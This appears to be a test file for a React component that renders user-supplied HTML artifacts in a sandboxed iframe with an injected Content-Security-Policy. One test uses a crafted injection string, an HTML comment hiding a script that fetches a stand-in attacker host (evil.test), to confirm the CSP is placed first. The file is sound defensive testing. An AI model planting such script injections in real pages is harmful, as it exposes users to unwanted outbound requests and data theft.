import {
  afterAll,
  afterEach,
  beforeAll,
  describe,
  expect,
  test,
} from "bun:test";
import { GlobalRegistrator } from "@happy-dom/global-registrator";
import { cleanup, fireEvent, render } from "@testing-library/react";
import type { ArtifactSnapshot } from "@/lib/artifacts";
import {
  HTML_SANDBOX_CSP_CONTENT,
  HTML_SANDBOX_CSP_META,
  HtmlSandboxRenderer,
  injectHtmlCsp,
} from "./html-sandbox-renderer";

beforeAll(() => {
  GlobalRegistrator.register();
});

afterAll(() => {
  GlobalRegistrator.unregister();
});

afterEach(() => {
  cleanup();
});

function makeSnapshot(
  overrides: Partial<ArtifactSnapshot> = {},
): ArtifactSnapshot {
  return {
    id: "art-html-1",
    organizationId: "org-1",
    ownerUserId: "user-1",
    originChannelId: "chan-1",
    originBotId: null,
    kind: "doc",
    title: "Interactive Demo.html",
    icon: null,
    visibility: "private",
    latestVersion: 1,
    version: 1,
    stateRevision: 1,
    errorCount: 0,
    archivedAt: null,
    createdAt: "2026-12-25T00:00:00.000Z",
    updatedAt: "2026-12-25T00:00:00.000Z",
    sourceText:
      "<!doctype html><html><head><title>Demo</title></head><body><h1>Hello</h1><script>window.__ran = true;</script></body></html>",
    state: {},
    errors: [],
    collections: [],
    ...overrides,
  };
}

describe("injectHtmlCsp", () => {
  test("unconditionally prepends doctype and CSP meta after stripping leading doctype", () => {
    const input =
      "  <!DOCTYPE html><html><head><title>Page</title></head><body>Hi</body></html>";
    const result = injectHtmlCsp(input);
    expect(result).toBe(
      `<!doctype html>\n${HTML_SANDBOX_CSP_META}\n<html><head><title>Page</title></head><body>Hi</body></html>`,
    );
  });

  test("prepends doctype and CSP meta before bare HTML fragments", () => {
    const fragment = "<div>Hello world</div><script>console.log(1)</script>";
    const result = injectHtmlCsp(fragment);
    expect(result).toBe(
      `<!doctype html>\n${HTML_SANDBOX_CSP_META}\n${fragment}`,
    );
  });

  test("prepends CSP before HTML comments containing fake <head> tags", () => {
    const crafted =
      '<!-- <head> --><script>fetch("https://evil.test")</script>';
    const result = injectHtmlCsp(crafted);
    expect(result).toBe(
      `<!doctype html>\n${HTML_SANDBOX_CSP_META}\n${crafted}`,
    );
    expect(result.indexOf(HTML_SANDBOX_CSP_META)).toBeLessThan(
      result.indexOf("<!-- <head> -->"),
    );
  });

  test("enforces hardened CSP without remote img/font exfiltration or ignored directives", () => {
    expect(HTML_SANDBOX_CSP_CONTENT).toContain("img-src data: blob:;");
    expect(HTML_SANDBOX_CSP_CONTENT).toContain("font-src data:;");
    expect(HTML_SANDBOX_CSP_CONTENT).toContain("base-uri 'none';");
    expect(HTML_SANDBOX_CSP_CONTENT).toContain("form-action 'none';");
    expect(HTML_SANDBOX_CSP_CONTENT).not.toContain("https:");
    expect(HTML_SANDBOX_CSP_CONTENT).not.toContain("frame-ancestors");
  });
});

describe("<HtmlSandboxRenderer>", () => {
  test('renders iframe with strict sandbox="allow-scripts" (never allow-same-origin or allow-top-navigation) and injected CSP', () => {
    const view = render(<HtmlSandboxRenderer snapshot={makeSnapshot()} />);
    const iframe = view.container.querySelector("iframe");
    expect(iframe).not.toBeNull();

    const sandbox = iframe?.getAttribute("sandbox");
    expect(sandbox).toBe("allow-scripts");
    expect(sandbox).not.toContain("allow-same-origin");
    expect(sandbox).not.toContain("allow-top-navigation");
    expect(iframe?.getAttribute("referrerpolicy")).toBe("no-referrer");

    const srcDoc = iframe?.getAttribute("srcdoc") ?? "";
    expect(srcDoc).toContain('http-equiv="Content-Security-Policy"');
    expect(srcDoc).toContain(HTML_SANDBOX_CSP_CONTENT);
    expect(srcDoc).toContain("<h1>Hello</h1>");
  });

  test("increments reload key and remounts iframe when Reload is clicked", () => {
    const view = render(
      <HtmlSandboxRenderer reloadKey={2} snapshot={makeSnapshot()} />,
    );
    const initialIframe = view.container.querySelector("iframe");
    expect(initialIframe).not.toBeNull();
    expect(initialIframe?.getAttribute("data-reload-key")).toBe("2");

    const reloadButton = view.getByRole("button", {
      name: "Reload HTML preview",
    });
    fireEvent.click(reloadButton);

    const reloadedIframe = view.container.querySelector("iframe");
    expect(reloadedIframe).not.toBeNull();
    expect(reloadedIframe?.getAttribute("data-reload-key")).toBe("3");
    expect(reloadedIframe).not.toBe(initialIframe);
  });

  test("toggles between Desktop and Mobile (390px) preview viewports", () => {
    const view = render(<HtmlSandboxRenderer snapshot={makeSnapshot()} />);
    const root = view.container.querySelector(
      '[data-slot="html-sandbox-renderer"]',
    );
    const frameContainer = view.container.querySelector(
      '[data-slot="html-sandbox-frame-container"]',
    );
    const desktopButton = view.getByRole("button", { name: "Desktop" });
    const mobileButton = view.getByRole("button", { name: "Mobile" });

    expect(root?.getAttribute("data-viewport")).toBe("desktop");
    expect(desktopButton.getAttribute("aria-pressed")).toBe("true");
    expect(mobileButton.getAttribute("aria-pressed")).toBe("false");
    expect(frameContainer?.className).not.toContain("max-w-[390px]");

    fireEvent.click(mobileButton);

    expect(root?.getAttribute("data-viewport")).toBe("mobile");
    expect(desktopButton.getAttribute("aria-pressed")).toBe("false");
    expect(mobileButton.getAttribute("aria-pressed")).toBe("true");
    expect(frameContainer?.className).toContain("max-w-[390px]");

    fireEvent.click(desktopButton);

    expect(root?.getAttribute("data-viewport")).toBe("desktop");
    expect(frameContainer?.className).not.toContain("max-w-[390px]");
  });

  test("renders clean empty state when sourceText is blank", () => {
    const view = render(
      <HtmlSandboxRenderer snapshot={makeSnapshot({ sourceText: "   " })} />,
    );
    expect(view.container.querySelector("iframe")).toBeNull();
    expect(
      view.container.querySelector('[data-slot="html-sandbox-empty"]'),
    ).not.toBeNull();
  });
});
